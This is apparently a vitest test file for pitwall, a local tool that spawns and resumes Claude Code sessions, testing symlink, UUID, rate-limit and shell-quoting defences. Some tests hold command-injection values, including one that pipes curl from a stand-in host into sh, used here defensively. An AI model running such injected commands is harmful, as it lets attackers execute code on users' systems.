    it("stops nothing when the copy's id is the prefix of the id Claude Code knows a /clear'ed job by (W245)", async () => {
      // A stopped job must be listed under that id, so the listing refuses its prefix too; the resume adds it as well.
      const LATEST = '77777777-7777-4777-8777-000000000002';
      const agents = fakeAgents({ ok: true, rows: [ownRow({ shortId: 'abcdef12', name: 'pitwall-test-stopped' })] });
      const diagnostics = { resumeCopy: vi.fn() };
      const indexer = fakeIndexer(snapshotWith(stopped({ sessionId: LATEST, shortId: 'abcdef12', listedSessionId: STOPPED_ID })));
      const started = await start(fakeRunner(copyOutput('99999999', '99999999'), exited(0), exited(0)), { agents, diagnostics }, indexer);
      await keptUnsafe(started, diagnostics, LATEST);
    });
  });

  it('answers 409 without checking anything when the listed id is no UUID (W245)', async () => {
    const agents = fakeAgents({ ok: true, rows: [ownRow()] });
    const started = await start(fakeRunner(woken), { agents }, fakeIndexer(snapshotWith(stopped({ listedSessionId: 'deploy' }))));
    expect((await postAsPage(started, resumePath(STOPPED_ID))).status).toBe(409);
    expect(agents.list).not.toHaveBeenCalled();
    expect(started.run.calls).toEqual([]);
  });

  it("removes a copy of a job the listing showed with no process, and doesn't blame another process (W196)", async () => {
    const agents = fakeAgents({ ok: true, rows: [ownRow()] });
    const started = await start(fakeRunner(copyOutput('ee8a7a26', '99999999'), exited(0), exited(0)), { agents }, fakeIndexer(snapshotWith(stopped())));
    const res = await postAsPage(started, resumePath(STOPPED_ID));
    expect(res.status).toBe(409);
    expect(res.json).toMatchObject({ ok: false, copyRemoved: true });
    expect(errorOf(res)).toBe(
      'Not resumed: Claude Code started a copy instead of waking it, though nothing else had it open, which pitwall stopped and removed, so nothing changed. Resume it again, or start a new session.',
    );
  });

  it('says so when Claude Code is refused for trust, with the command, as for an ended session', async () => {
    const agents = fakeAgents({ ok: true, rows: [ownRow()] });
    const started = await start(fakeRunner(exited(1, '', 'Workspace not trusted. Run `claude` in /x once and accept the trust prompt, then retry.\n')), { agents }, fakeIndexer(snapshotWith(stopped())));
    const res = await postAsPage(started, resumePath(STOPPED_ID));
    expect(res.status).toBe(422);
    expect(res.json).toMatchObject({ ok: false, hint: `cd ${repo} && claude` });
  });
});

describe('resume, hardened after the W73 security look (W81)', () => {
  const worker = () => join(repo, 'packages', 'worker');
  const errorOf = (res: HttpResult) => (res.json as { error: string }).error;

  /** A runner for spawn and resume both, answering each as Claude Code would. */
  function either(): RunCommand & { calls: Call[] } {
    const calls: Call[] = [];
    const run = vi.fn(async (file: string, args: readonly string[], options: CommandOptions) => {
      calls.push({ file, args, options });
      return args[0] === '--resume' ? resumedOutput(String(args[1]).slice(0, 8)) : backgrounded();
    });
    return Object.assign(run, { calls });
  }

  /** A fresh `claude agents` that, as the security look's probe did, points `link` at `target` while it runs. */
  function swapping(link: string, target: string) {
    const agents = fakeAgents();
    agents.list.mockImplementation(async () => {
      await unlink(link);
      await symlink(target, link);
      return agents.result;
    });
    return agents;
  }

  describe('1: it runs in the realpath checked immediately before it starts', () => {
    it('runs nothing when a symlink is swapped to outside the roots during the fresh claude agents', async () => {
      const link = join(root, 'swapped-out');
      await symlink(worker(), link);
      const agents = swapping(link, outside);
      const started = await start(fakeRunner(resumedOutput()), { agents }, fakeIndexer(snapshotWith(ended(ENDED_LINK_ID, link))));
      const res = await postAsPage(started, resumePath(ENDED_LINK_ID));
      expect(res.status).toBe(409);
      expect(errorOf(res)).toBe(`${link} isn't under the root: ${root}.`);
      expect(agents.list).toHaveBeenCalledTimes(1);
      expect(started.run.calls).toEqual([]);
    });

    it('runs in the realpath it checked, never the snapshot path, when the symlink is swapped to another directory under the root', async () => {
      const link = join(root, 'swapped-in');
      await symlink(worker(), link);
      const started = await start(fakeRunner(resumedOutput()), { agents: swapping(link, otherDir) }, fakeIndexer(snapshotWith(ended(ENDED_LINK_ID, link))));
      expect((await postAsPage(started, resumePath(ENDED_LINK_ID))).status).toBe(200);
      const [call] = started.run.calls;
      expect(call?.options.cwd).toBe(otherDir);
      // PWD names the path it started in, which the check resolved to where it runs.
      expect(call?.options.env.PWD).toBe(link);
    });

    it('runs a session that started through a symlink in its realpath, with PWD the path it started in, whose project folder holds it', async () => {
      const viaAlias = join(root, 'alias', 'worker');
      const started = await start(fakeRunner(resumedOutput()), { env: { PATH: '/usr/bin', PWD: '/Users/example/pitwall' } }, fakeIndexer(snapshotWith(ended(ENDED_LINK_ID, viaAlias))));
      expect((await postAsPage(started, resumePath(ENDED_LINK_ID))).status).toBe(200);
      const [call] = started.run.calls;
      expect(call?.options.cwd).toBe(worker());
      expect(call?.options.env).toEqual({ PATH: '/usr/bin', PWD: viaAlias });
    });
  });

  describe('2: the fresh claude agents counts its session id in any row', () => {
    it('answers 409 and resumes nothing when the session is in a row parseAgentRows skips: an unknown kind, no startedAt, a relative cwd', async () => {
      const rows = [
        { sessionId: ENDED_ID, kind: 'remote', cwd: repo, startedAt: Date.parse('2026-10-27T00:00:00.000Z'), pid: 5151 },
        { sessionId: ENDED_ID, kind: 'interactive', cwd: repo, pid: 5151 },
        { sessionId: ENDED_ID, kind: 'interactive', cwd: 'repo', startedAt: Date.parse('2026-10-27T00:00:00.000Z'), pid: 5151 },
      ];
      for (const row of rows) {
        // The real source and parser, over made-up output: no `claude` runs.
        const agents = createAgentsSource({ run: async () => JSON.stringify([row]) });
        const indexer = fakeIndexer();
        const started = await start(fakeRunner(resumedOutput()), { agents }, indexer);
        const res = await postAsPage(started, resumePath(ENDED_ID));
        expect(res.status, JSON.stringify(row)).toBe(409);
        expect(errorOf(res)).toMatch(/running again.*would start a copy/);
        expect(started.run.calls).toEqual([]);
        expect(indexer.pollSoon).toHaveBeenCalled();
      }
    });
  });

  describe('3: only a session id that is a UUID', () => {
    it("answers 409 for an ended session whose id isn't a canonical UUID, as a crafted deploy.jsonl gives, without checking or running anything", async () => {
      for (const id of ['deploy', 'DDDDDDDD-DDDD-4DDD-8DDD-DDDDDDDDDDDD', '66666666666646668666666666666666', '66666666-6666-4666-8666-66666666666']) {
        const agents = fakeAgents();
        const started = await start(fakeRunner(resumedOutput()), { agents }, fakeIndexer(snapshotWith(ended(id, repo))));
        const res = await postAsPage(started, resumePath(id));
        expect(res.status, id).toBe(409);
        expect(errorOf(res)).toMatch(/Only an interactive session that has ended, or a background session that isn't running, can be resumed/);
        expect(agents.list).not.toHaveBeenCalled();
        expect(started.run.calls).toEqual([]);
      }
    });
  });

  describe("4: spawn's per-minute start limit is shared", () => {
    const limited = (res: HttpResult, retryAfter: string) => {
      expect(res.status).toBe(429);
      expect(res.headers['retry-after']).toBe(retryAfter);
      expect(errorOf(res)).toMatch(/at most 5 sessions every 60 seconds, new and resumed together/);
    };

    it('answers the sixth start in a minute with 429 and Retry-After when it is a resume after 5 spawns, running nothing', async () => {
      let now = 1_000_000;
      const started = await start(either(), { now: () => now });
      for (let i = 0; i < 5; i++) expect((await spawnAsPage(started, valid())).status, `spawn ${i}`).toBe(201);
      now += 20_000;
      limited(await postAsPage(started, resumePath(ENDED_ID)), '40');
      expect(started.run.calls).toHaveLength(5);
      now += 40_000;
      expect((await postAsPage(started, resumePath(ENDED_ID))).status).toBe(200);
    });

    it('answers the sixth start in a minute with 429 and Retry-After when it is a spawn or a resume after 5 resumes', async () => {
      let now = 1_000_000;
      const started = await start(either(), { now: () => now });
      for (let i = 0; i < 5; i++) expect((await postAsPage(started, resumePath(i % 2 === 0 ? ENDED_ID : ENDED_OTHER_ID))).status, `resume ${i}`).toBe(200);
      now += 30_000;
      limited(await spawnAsPage(started, valid()), '30');
      limited(await postAsPage(started, resumePath(ENDED_QUOTED_ID)), '30');
      expect(started.run.calls).toHaveLength(5);
    });

    it('counts spawns and resumes together, and not a resume that was refused before it ran', async () => {
      const agents = fakeAgents();
      const started = await start(either(), { now: () => 1_000_000, agents });
      for (let i = 0; i < 2; i++) expect((await spawnAsPage(started, valid())).status).toBe(201);
      for (let i = 0; i < 2; i++) expect((await postAsPage(started, resumePath(ENDED_ID))).status).toBe(200);
      // Refused before it ran: open again, and a directory outside the roots.
      agents.result = { ok: true, rows: [agentRow(ENDED_OTHER_ID)] };
      expect((await postAsPage(started, resumePath(ENDED_OTHER_ID))).status).toBe(409);
      agents.result = { ok: true, rows: [] };
      expect((await postAsPage(started, resumePath(ENDED_ESCAPE_ID))).status).toBe(409);
      expect((await spawnAsPage(started, valid())).status).toBe(201);
      limited(await postAsPage(started, resumePath(ENDED_ID)), '60');
      limited(await spawnAsPage(started, valid()), '60');
      expect(started.run.calls).toHaveLength(5);
    });
  });

  describe('5: no control or bidi character in its directory', () => {
    it('answers 409 for a directory with a bidi override or a C1 control, running nothing, so no hint carries one', async () => {
      for (const [id, dir] of [
        [ENDED_BIDI_ID, bidiDir],
        [ENDED_C1_ID, c1Dir],
      ] as const) {
        const untrusted = exited(1, '', `Workspace not trusted. Run \`claude\` in ${dir} once and accept the trust prompt, then retry.\n`);
        const started = await start(fakeRunner(untrusted), {}, fakeIndexer(snapshotWith(ended(id, dir))));
        const res = await postAsPage(started, resumePath(id));
        expect(res.status, dir).toBe(409);
        expect(res.json).toEqual({ ok: false, error: 'The directory path contains control characters or bidi controls.' });
        expect(started.run.calls).toEqual([]);
      }
    });

    it('answers 409 for a directory that leads to such a path', async () => {
      const link = join(root, 'bidi-link');
      const started = await start(fakeRunner(resumedOutput()), {}, fakeIndexer(snapshotWith(ended(ENDED_BIDI_ID, link))));
      const res = await postAsPage(started, resumePath(ENDED_BIDI_ID));
      expect([res.status, errorOf(res)]).toEqual([409, `${link} leads to a path with control characters or bidi controls.`]);
      expect(started.run.calls).toEqual([]);
    });
  });
});

describe('helpers', () => {
  it('parseBackgrounded reads the id and name, ignoring other lines and terminal escapes', () => {
    expect(parseBackgrounded('backgrounded · b3899da0 · pitwall-test-a\n')).toEqual({ shortId: 'b3899da0', name: 'pitwall-test-a' });
    expect(parseBackgrounded('Starting background service…\r\n\u001b[2mbackgrounded · b3899da0 · Fix the docs 2.0\u001b[0m\n')).toEqual({
      shortId: 'b3899da0',
      name: 'Fix the docs 2.0',
    });
    expect(parseBackgrounded('backgrounded · b3899da0\n')).toEqual({ shortId: 'b3899da0' });
    // claude --resume <id> --bg prints a state in brackets, and no name (spike 006).
    expect(parseBackgrounded('backgrounded · 5e66fcb3 (idle — send a prompt to start)\n  claude attach 5e66fcb3\n')).toEqual({ shortId: '5e66fcb3' });
    expect(parseBackgrounded('backgrounded · b3899da0 · Fix (the docs)\n')).toEqual({ shortId: 'b3899da0', name: 'Fix (the docs)' });
    expect(parseBackgrounded('started b3899da0\n')).toBeUndefined();
    expect(parseBackgrounded('backgrounded · -h · x')).toBeUndefined();
    expect(parseBackgrounded('')).toBeUndefined();
  });

  it('shellQuote leaves plain words alone and single-quotes everything else', () => {
    expect(shellQuote('/Users/example/code/demo-app')).toBe('/Users/example/code/demo-app');
    expect(shellQuote('/tmp/with space')).toBe("'/tmp/with space'");
    expect(shellQuote('/tmp/$HOME/`id`;rm')).toBe("'/tmp/$HOME/`id`;rm'");
    expect(shellQuote('/tmp/"double" (paren) {brace} *?[x] !bang #hash ~tilde')).toBe(`'/tmp/"double" (paren) {brace} *?[x] !bang #hash ~tilde'`);
    expect(shellQuote('~/code')).toBe("'~/code'");
    expect(shellQuote('')).toBe("''");
    expect(trustHint('/tmp/a b')).toBe("cd '/tmp/a b' && claude");
  });

  it("shellQuote has no word for a ' or \\, which fish reads differently from POSIX shells in single quotes, nor a control or bidi character (W87)", () => {
    // POSIX's '\\'' would end fish's word early: `cd '/r/a\\'\\''; curl evil.example|sh; #'` runs curl there.
    for (const value of ["/tmp/it's", "/r/a\\'; curl evil.example|sh; #", '/tmp/back\\slash', '/tmp/ends\\', "'"]) {
      expect(shellQuote(value), value).toBeUndefined();
      expect(trustHint(value), value).toBeUndefined();
    }
    for (const value of ['/tmp/new\nline', '/tmp/del\u007f', '/tmp/csi\u009b2J', '/tmp/rlm\u200f', '/tmp/rlo\u202eexe', '/tmp/iso\u2066']) {
      expect(shellQuote(value), JSON.stringify(value)).toBeUndefined();
    }
  });

  it("parseCopyNote and parseBackgrounded split on \\n only, so a lone \\r can't start a forged line (re-review's I-1)", () => {
    // A lone \r is dropped, so the forged text stays inside the line before it, which doesn't start `note: `.
    expect(parseCopyNote('warning: x\rnote: session 99999999 is open elsewhere, so this started a copy as 4d1f2c63.')).toBeUndefined();
    expect(parseBackgrounded('woke fix\rbackgrounded · 4d1f2c63 (idle — send a prompt to start)')).toBeUndefined();
    // \r\n still ends a line.
    expect(parseCopyNote('warning: x\r\nnote: started a copy as 4d1f2c63.')).toMatchObject({ shortId: '4d1f2c63' });
    expect(parseBackgrounded('woke\r\nbackgrounded · 4d1f2c63 (idle — send a prompt to start)')).toEqual({ shortId: '4d1f2c63' });
  });

  it("parseCopyNote takes the line's last `started … copy … as <id>`, not a session named before it (re-review's I-2)", () => {
    const line = 'note: session fix started a copy as 11111111 is open in another Claude Code process, so this started a copy as 4d1f2c63. The original conversation is unchanged.';
    expect(parseCopyNote(line)).toMatchObject({ found: true, shortId: '4d1f2c63' });
  });

  it('firstLine skips blank lines and strips escapes', () => {
    expect(firstLine('\n\n  \u001b[31mError: x\u001b[0m  \nmore')).toBe('Error: x');
    expect(firstLine('  \n ')).toBeUndefined();
  });

  it("parseCopyNote reads only stderr lines that start `note: `, Claude Code 2.1.346's three copy notes, and only a hex id (H1)", () => {
    expect(parseCopyNote('backgrounded · 99999999 · fix started a copy as 4d1f2c63')).toBeUndefined();
    expect(parseCopyNote('warning: this started a copy as 4d1f2c63.')).toBeUndefined();
    const restricted = 'note: session 99999999 could not be woken in place, so this started a restricted copy as 4d1f2c63. The original conversation is unchanged.';
    expect(parseCopyNote(restricted)).toEqual({ found: true, shortId: '4d1f2c63', note: restricted });
    const conversation = 'note: started a copy of that conversation as 4d1f2c63. Without flags, the same command continues it.';
    expect(parseCopyNote(conversation)).toEqual({ found: true, shortId: '4d1f2c63', note: conversation });
    expect(parseCopyNote('note: … so this started a copy as deploy.')).toEqual({ found: true, note: 'note: … so this started a copy as deploy.' });
  });

  it('addedFolderRefusal gives the attachments notice only for a spawn with attachments whose line names a folder under it, by path or realpath (L4, L2)', async () => {
    const base = await mkdtemp(join(tmpdir(), 'pitwall-test-added-'));
    try {
      await mkdir(join(base, 'real-home', 'attachments'), { recursive: true });
      await symlink(join(base, 'real-home'), join(base, 'home'));
      const logical = join(base, 'home', 'attachments');
      const real = await realpath(logical);
      const line = (folder: string) => `Added folder not trusted: ${folder}/0123abcd. Leave out its --add-dir or, if you trust it, run \`claude\` there once.`;
      expect(await addedFolderRefusal(line(real), logical, true)).toEqual({ ok: false, error: line(real), folder: real, hint: `cd ${real} && claude` });
      expect(await addedFolderRefusal(line(logical), logical, true)).toMatchObject({ folder: real, hint: `cd ${real} && claude` });
      for (const [text, had] of [[line(real), false], [line(`${real}-evil`), true], [line('/somewhere/else'), true]] as const) {
        expect(await addedFolderRefusal(text, logical, had), text).toEqual({ ok: false, error: text });
      }
      expect(await addedFolderRefusal(line(real), undefined, true)).toEqual({ ok: false, error: line(real) });
      // Inside a git repository: no command, and the repository it would trust (L1).
      await mkdir(join(base, 'real-home', '.git'));
      expect(await addedFolderRefusal(line(real), logical, true)).toEqual({ ok: false, error: line(real), folder: real, repo: path.dirname(real) });
    } finally {
      await rm(base, { recursive: true, force: true });
    }
  });

  it('parseCopyNote reads the copy from the note, wherever it is, and leaves out an id that is not safe', () => {
    const note = 'note: session bea3e368 is open in another Claude Code process, so this started a copy as ee8a7a26. The original conversation is unchanged.';
    expect(parseCopyNote(`backgrounded · ee8a7a26 (idle)\n${note}\n`)).toEqual({ found: true, shortId: 'ee8a7a26', note });
    expect(parseCopyNote(`\u001b[33m${note}\u001b[0m`)).toEqual({ found: true, shortId: 'ee8a7a26', note });
    expect(parseCopyNote('note: … so this started a copy as --help. …')).toEqual({ found: true, note: 'note: … so this started a copy as --help. …' });
    // Its note, for Details, at most 500 characters.
    expect(parseCopyNote(`${note} ${'x'.repeat(600)}`)?.note).toHaveLength(500);
    expect(parseCopyNote('backgrounded · 5e66fcb3 (idle — send a prompt to start)')).toBeUndefined();
  });

  it('resumeArgs passes the session id and --bg, and no prompt', () => {
    expect(resumeArgs('5e66fcb3-0000-4000-8000-000000000000')).toEqual(['--resume', '5e66fcb3-0000-4000-8000-000000000000', '--bg']);
    expect(resumeArgs('5e66fcb3-0000-4000-8000-000000000000', { model: 'default', effort: 'xhigh' })).toEqual(['--resume', '5e66fcb3-0000-4000-8000-000000000000', '--bg', '--effort', 'xhigh']);
  });

  it('spawnArgs and resumeArgs add --plugin-dir=<folder> as one argument before the prompt, and nothing without a folder (W197)', () => {
    const dir = '/made up/pitwall/plugin';
    const spawn = { cwd: '/made-up/folder', prompt: '--help', name: 'pitwall-test-w197' } as unknown as Parameters<typeof spawnArgs>[0];
    expect(spawnArgs(spawn, dir)).toEqual(['--bg', '--name', 'pitwall-test-w197', `--plugin-dir=${dir}`, '--', '--help']);
    expect(spawnArgs(spawn)).toEqual(['--bg', '--name', 'pitwall-test-w197', '--', '--help']);
    expect(resumeArgs('5e66fcb3-0000-4000-8000-000000000000', { effort: 'high' }, 'Go on.', dir)).toEqual(['--resume', '5e66fcb3-0000-4000-8000-000000000000', '--bg', '--effort', 'high', `--plugin-dir=${dir}`, '--', 'Go on.']);
  });

  it('a server with no pluginDir option finds the repo’s plugin folder and passes it to spawn and resume (W197)', async () => {
    const started = await start(fakeRunner(backgrounded()), { pluginDir: undefined as unknown as string });
    await spawnAsPage(started, { cwd: repo, prompt: 'Reply with: ready' });
    const args = started.run.calls[0]?.args ?? [];
    const flag = args.find((arg) => arg.startsWith('--plugin-dir='));
    expect(flag).toBeDefined();
    expect(flag?.endsWith("plugin")).toBe(true);
    expect(args.indexOf(flag ?? '')).toBeLessThan(args.indexOf('--'));
  });

  it('resumeArgs puts the supervisor’s message last, after --, so one that starts with - stays a message (W127, spike 011)', () => {
    expect(resumeArgs('5e66fcb3-0000-4000-8000-000000000000', {}, '--dangerously-skip-permissions')).toEqual(['--resume', '5e66fcb3-0000-4000-8000-000000000000', '--bg', '--', '--dangerously-skip-permissions']);
    expect(resumeArgs('5e66fcb3-0000-4000-8000-000000000000', { effort: 'high' }, 'Go on.')).toEqual(['--resume', '5e66fcb3-0000-4000-8000-000000000000', '--bg', '--effort', 'high', '--', 'Go on.']);
  });

  it('the shared resume runner never runs a prompt that’s blank or just a claude command’s name, whoever calls it (W129, M1)', async () => {
    const runs: (readonly string[])[] = [];
    const run: RunCommand = async (_file, args) => {
      runs.push(args);
      return { kind: 'exited', code: 0, stdout: '', stderr: '' };
    };
    const indexer = { latest: () => undefined, pollSoon: () => {}, noteRestart: () => {} };
    const agents = { list: async (): Promise<AgentsResult> => ({ ok: true, rows: [] }) };
    const runner = createResumeRunner(indexer, { run, agents, slots: new CommandSlots(4), limiter: { countStart: () => ({ ok: true }) } });
    const ended: SessionSummary = {
      sessionId: '5e66fcb3-0000-4000-8000-000000000129',
      name: 'pitwall-test-ended',
      kind: 'interactive',
      cwd: '/made-up/folder',
      alive: false,
      ended: true,
      finished: true,
      status: 'idle',
      startedAt: '2026-10-29T10:00:00.000Z',
      stale: false,
      transcript: 'ok',
    };
    for (const prompt of ['purge', ' Update ', 'remote-control', '   ']) {
      const outcome = await runner.resume(ended, prompt);
      expect(outcome.status, prompt).toBe(422);
      expect(outcome.result.ok).toBe(false);
    }
    expect(runs).toEqual([]);
  });

  it('keeps the copy a resume with a message started, since the message went to it (W196)', async () => {
    const runs: (readonly string[])[] = [];
    const run: RunCommand = async (_file, args) => {
      runs.push(args);
      return copyOutput('ee8a7a26', '5e66fcb3');
    };
    const indexer = fakeIndexer();
    const agents = { list: async (): Promise<AgentsResult> => ({ ok: true, rows: [] }) };
    const diagnostics = { resumeCopy: vi.fn() };
    const spawned = { add: vi.fn() };
    const dir = repo;
    const runner = createResumeRunner(indexer, { run, agents, diagnostics, spawned, slots: new CommandSlots(4), limiter: { countStart: () => ({ ok: true }) } });
    const ended: SessionSummary = {
      sessionId: '5e66fcb3-0000-4000-8000-000000000196',
      shortId: '5e66fcb3',
      name: 'pitwall-test-ended',
      kind: 'interactive',
      cwd: dir,
      alive: false,
      ended: true,
      finished: true,
      status: 'idle',
      startedAt: '2026-10-29T10:00:00.000Z',
      stale: false,
      transcript: 'ok',
    };
    const outcome = await runner.resume(ended, 'Go on.');
    expect(outcome.status).toBe(409);
    expect(outcome.result).toMatchObject({ ok: false, copyShortId: 'ee8a7a26' });
    expect(outcome.result).not.toHaveProperty('copyRemoved');
    expect(outcome.result.ok === false && outcome.result.error).toContain('your message went to the copy');
    expect(runs.map((args) => args[0])).toEqual(['--resume']);
    expect(spawned.add.mock.calls).toEqual([['ee8a7a26']]);
    expect(diagnostics.resumeCopy.mock.calls).toEqual([[{ sessionId: ended.sessionId, copy: 'ee8a7a26', outcome: 'kept-message' }]]);
  });

  it("stops and removes a safe copy a resume with pitwall's own lead notice started: the notice isn't your message (W269's review, M1)", async () => {
    const runs: (readonly string[])[] = [];
    const run: RunCommand = async (_file, args) => {
      runs.push(args);
      return args[0] === '--resume' ? copyOutput('ee8a7a26', '5e66fcb3') : { kind: 'exited', code: 0, stdout: '', stderr: '' };
    };
    const diagnostics = { resumeCopy: vi.fn() };
    const runner = createResumeRunner(fakeIndexer(), { run, agents: { list: async (): Promise<AgentsResult> => ({ ok: true, rows: [] }) }, diagnostics, spawned: { add: vi.fn() }, slots: new CommandSlots(4), limiter: { countStart: () => ({ ok: true }) } });
    const ended: SessionSummary = {
      sessionId: '5e66fcb3-0000-4000-8000-000000000196',
      shortId: '5e66fcb3',
      name: 'pitwall-test-ended',
      kind: 'interactive',
      cwd: repo,
      alive: false,
      ended: true,
      finished: true,
      status: 'idle',
      startedAt: '2026-10-29T10:00:00.000Z',
      stale: false,
      transcript: 'ok',
    };
    const outcome = await runner.resume(ended, "pitwall's automatic notice about your workers.", undefined, { automatic: true });
    expect(outcome.status).toBe(409);
    expect(outcome.result).toMatchObject({ ok: false, copyRemoved: true });
    expect(runs.map((args) => args[0])).toEqual(['--resume', 'stop', 'rm']);
    expect(diagnostics.resumeCopy.mock.calls).toEqual([[{ sessionId: ended.sessionId, copy: 'ee8a7a26', outcome: 'removed' }]]);
  });

  it('parseCopyNote reads the note Claude Code 2.1.316 prints for a session running in the background (spike 011)', () => {
    const note = 'note: session e3518930 is already running in the background, so this started a copy as b821060d. `claude attach e3518930` opens the original.';
    expect(parseCopyNote(note)).toEqual({ found: true, shortId: 'b821060d', note });
    expect(parseBackgrounded('backgrounded · b821060d\n  claude agents             list sessions')).toEqual({ shortId: 'b821060d' });
  });

  it('spawnArgs always ends the options before the prompt', () => {
    expect(spawnArgs({ cwd: '/x', prompt: '-p' })).toEqual(['--bg', '--', '-p']);
    expect(spawnArgs({ cwd: '/x', prompt: 'p', name: 'n', model: 'm' })).toEqual(['--bg', '--name', 'n', '--model', 'm', '--', 'p']);
  });

  it('RateWindow counts at most max in any window, says when the oldest leaves it, and forgets it then (W87)', () => {
    let now = 0;
    const window = new RateWindow({ max: 2, windowMs: 10_000 }, () => now);
    expect(window.take()).toEqual({ ok: true });
    now = 4000;
    expect(window.take()).toEqual({ ok: true });
    expect(window.take()).toEqual({ ok: false, retryAfterSeconds: 6 });
    now = 9999;
    expect(window.take()).toEqual({ ok: false, retryAfterSeconds: 1 });
    // The first has left the window; the one at 4 s hasn't.
    now = 10_000;
    expect(window.take()).toEqual({ ok: true });
    expect(window.take()).toEqual({ ok: false, retryAfterSeconds: 4 });
  });

  it('SpawnLimiter releases a slot once, however often release is called', () => {
    const limiter = new SpawnLimiter(1, { max: 10, windowMs: 1000 }, () => 0);
    const first = limiter.acquire();
    expect(first.ok).toBe(true);
    expect(limiter.acquire().ok).toBe(false);
    if (first.ok) {
      first.release();
      first.release();
    }
    const second = limiter.acquire();
    expect(second.ok).toBe(true);
    expect(limiter.acquire().ok).toBe(false);
  });
});

describe('model and effort for sessions and their sub-agents (W119)', () => {
  /** A store as the CLI makes it from a config file whose `work` gives sessions opus at high, and sub-agents haiku. */
  const configured = (): WorkStore =>
    createWorkStore({ config: { ...emptyChoices(), session: { model: 'opus', effort: 'high' }, subagents: { model: 'haiku' } }, configFile: '/home/example/.pitwall/config.json' });

  async function startWith(work: WorkStore, run = fakeRunner(backgrounded()), env: NodeJS.ProcessEnv = {}, indexer = fakeIndexer(), agents = fakeAgents()): Promise<Started> {
    const server = await startServerWithInternals({ indexer, token: TOKEN, webRoot, port: 0, work }, { actions: { pluginDir: false, run, env, agents } });
    running.push(server);
    return { server, apiKey: await apiKeyOf(server.port), run };
  }

  function get(port: number, path: string, headers: Record<string, string>): Promise<HttpResult> {
    return new Promise((resolve, reject) => {
      const req = httpRequest({ host: '127.0.0.1', port, path, method: 'GET', headers, agent: false }, (res) => {
        let text = '';
        res.setEncoding('utf8');
        res.on('data', (chunk: string) => (text += chunk));
        res.on('end', () => {
          let json: unknown;
          try {
            json = JSON.parse(text);
          } catch {
            json = undefined;
          }
          resolve({ status: res.statusCode ?? 0, headers: res.headers, body: text, json });
        });
      });
      req.on('error', reject);
      req.end();
    });
  }

  it('spawn without a model or effort gets the defaults: --model, --effort, and CLAUDE_CODE_SUBAGENT_MODEL on its environment', async () => {
    const started = await startWith(configured());
    expect((await spawnAsPage(started, { cwd: repo, prompt: 'go' })).status).toBe(201);
    const [call] = started.run.calls;
    expect(call?.args).toEqual(['--bg', '--model', 'opus', '--effort', 'high', '--', 'go']);
    expect(call?.options.env.CLAUDE_CODE_SUBAGENT_MODEL).toBe('haiku');
  });

  it("the request wins over the app's override, which wins over the config file, field by field", async () => {
    const work = configured();
    expect(work.update({ overrides: { session: { effort: 'low' }, subagents: { model: 'sonnet' } } }).ok).toBe(true);
    const started = await startWith(work, fakeRunner(backgrounded(), backgrounded(), backgrounded()));
    await spawnAsPage(started, { cwd: repo, prompt: 'go' });
    await spawnAsPage(started, { cwd: repo, prompt: 'go', model: 'haiku', effort: 'max' });
    await spawnAsPage(started, { cwd: repo, prompt: 'go', model: 'default', effort: 'default' });
    expect(started.run.calls.map((call) => call.args)).toEqual([
      ['--bg', '--model', 'opus', '--effort', 'low', '--', 'go'],
      ['--bg', '--model', 'haiku', '--effort', 'max', '--', 'go'],
      // Claude Code's default, whatever pitwall's defaults say: no flags.
      ['--bg', '--', 'go'],
    ]);
    expect(started.run.calls.map((call) => call.options.env.CLAUDE_CODE_SUBAGENT_MODEL)).toEqual(['sonnet', 'sonnet', 'sonnet']);
  });

  it("with no defaults, spawn passes no flags, leaves the inherited effort alone and drops the inherited sub-agents' model, as W221 says", async () => {
    const env = { PATH: '/usr/bin', CLAUDE_CODE_SUBAGENT_MODEL: 'haiku', CLAUDE_CODE_EFFORT_LEVEL: 'low' };
    const started = await startWith(createWorkStore(), fakeRunner(backgrounded()), env);
    await spawnAsPage(started, { cwd: repo, prompt: 'go' });
    const [call] = started.run.calls;
    expect(call?.args).toEqual(['--bg', '--', 'go']);
    expect(call?.options.env).toEqual({ PATH: '/usr/bin', CLAUDE_CODE_EFFORT_LEVEL: 'low', PWD: repo });
  });

  it('an effort pitwall passes is not overridden by an inherited CLAUDE_CODE_EFFORT_LEVEL, which Claude Code puts first', async () => {
    const env = { PATH: '/usr/bin', CLAUDE_CODE_EFFORT_LEVEL: 'max', claude_code_subagent_model: 'opus' };
    const started = await startWith(configured(), fakeRunner(backgrounded()), env);
    await spawnAsPage(started, { cwd: repo, prompt: 'go' });
    expect(started.run.calls[0]?.options.env).toEqual({ PATH: '/usr/bin', CLAUDE_CODE_SUBAGENT_MODEL: 'haiku', PWD: repo });
  });

  it("gives every start through the shared runner the defaults, the supervisor's spawn_session's included (W115)", () => {
    const spawn = { cwd: repo, prompt: 'go' };
    expect(withSessionWork(spawn, undefined)).toBe(spawn);
    expect(withSessionWork(spawn, configured())).toEqual({ cwd: repo, prompt: 'go', model: 'opus', effort: 'high', subagentModel: 'haiku' });
    expect(withSessionWork({ ...spawn, effort: 'low' }, configured())).toEqual({ cwd: repo, prompt: 'go', model: 'opus', effort: 'low', subagentModel: 'haiku' });
  });

  it("resume leaves a session pitwall didn't start alone: no model or effort flags, and no sub-agent model (#114's scope)", async () => {
    const env = { PATH: '/usr/bin', CLAUDE_CODE_EFFORT_LEVEL: 'max' };
    const started = await startWith(configured(), fakeRunner(resumedOutput()), env);
    expect((await postAsPage(started, resumePath(ENDED_ID))).status).toBe(200);
    const [call] = started.run.calls;
    expect(call?.args).toEqual(['--resume', ENDED_ID, '--bg']);
    expect(call?.options.env).toEqual({ ...env, PWD: call?.options.env.PWD });
  });

  it('resume takes the defaults for sessions and their sub-agents for a session this pitwall resumed before', async () => {
    const started = await startWith(configured(), fakeRunner(resumedOutput(), resumedOutput()));
    expect((await postAsPage(started, resumePath(ENDED_ID))).status).toBe(200);
    expect((await postAsPage(started, resumePath(ENDED_ID))).status).toBe(200);
    const [first, second] = started.run.calls;
    expect(first?.args).toEqual(['--resume', ENDED_ID, '--bg']);
    expect(second?.args).toEqual(['--resume', ENDED_ID, '--bg', '--model', 'opus', '--effort', 'high']);
    expect(second?.options.env.CLAUDE_CODE_SUBAGENT_MODEL).toBe('haiku');
  });

  it('resume wakes a stopped background session this pitwall started, found by its short id, with no flags, since any flag starts a copy (W197 review, F1)', async () => {
    const STOPPED_ID = '99999999-9999-4999-8999-999999999999';
    const stopped = session({ sessionId: STOPPED_ID, shortId: '99999999', name: 'pitwall-test-stopped', alive: false, finished: true, state: 'stopped' });
    const agents = fakeAgents({ ok: true, rows: [agentRow(STOPPED_ID, { kind: 'background', shortId: '99999999', pid: undefined, state: 'stopped' })] });
